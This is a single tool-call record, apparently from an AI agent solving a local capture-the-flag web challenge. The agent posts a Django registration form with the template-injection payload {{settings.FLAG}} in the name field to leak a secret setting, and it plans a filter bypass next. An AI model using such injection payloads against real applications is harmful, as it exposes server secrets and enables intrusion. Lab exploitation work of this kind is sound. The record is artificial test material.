# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 提交含{{settings.FLAG}}的step1表单并跟随重定向至step2获取session，为后续读取step3回显做准备","directly_call_identifier":"step1_submit_settings_flag_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=gKz3FGB9bheEIaUL9knsyODPu06lmn0f","keyword":"csrfmiddlewaretoken","method":"POST","post-params":"csrfmiddlewaretoken=NmW6aHw8juqnJx9bLfeJ3eRC9zTaPROVTWlZFdX7kBuRhxTMKpr1rSkhtpPl14E0\u0026name={{settings.FLAG}}\u0026password=SecurePass123!","redirect-times":1,"regexp-match":"csrfmiddlewaretoken|sessionid","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32790/accounts/register/step1/"},"next_movements":[{"id":"ssti_settings_and_filter_bypass","op":"doing"}]}
```

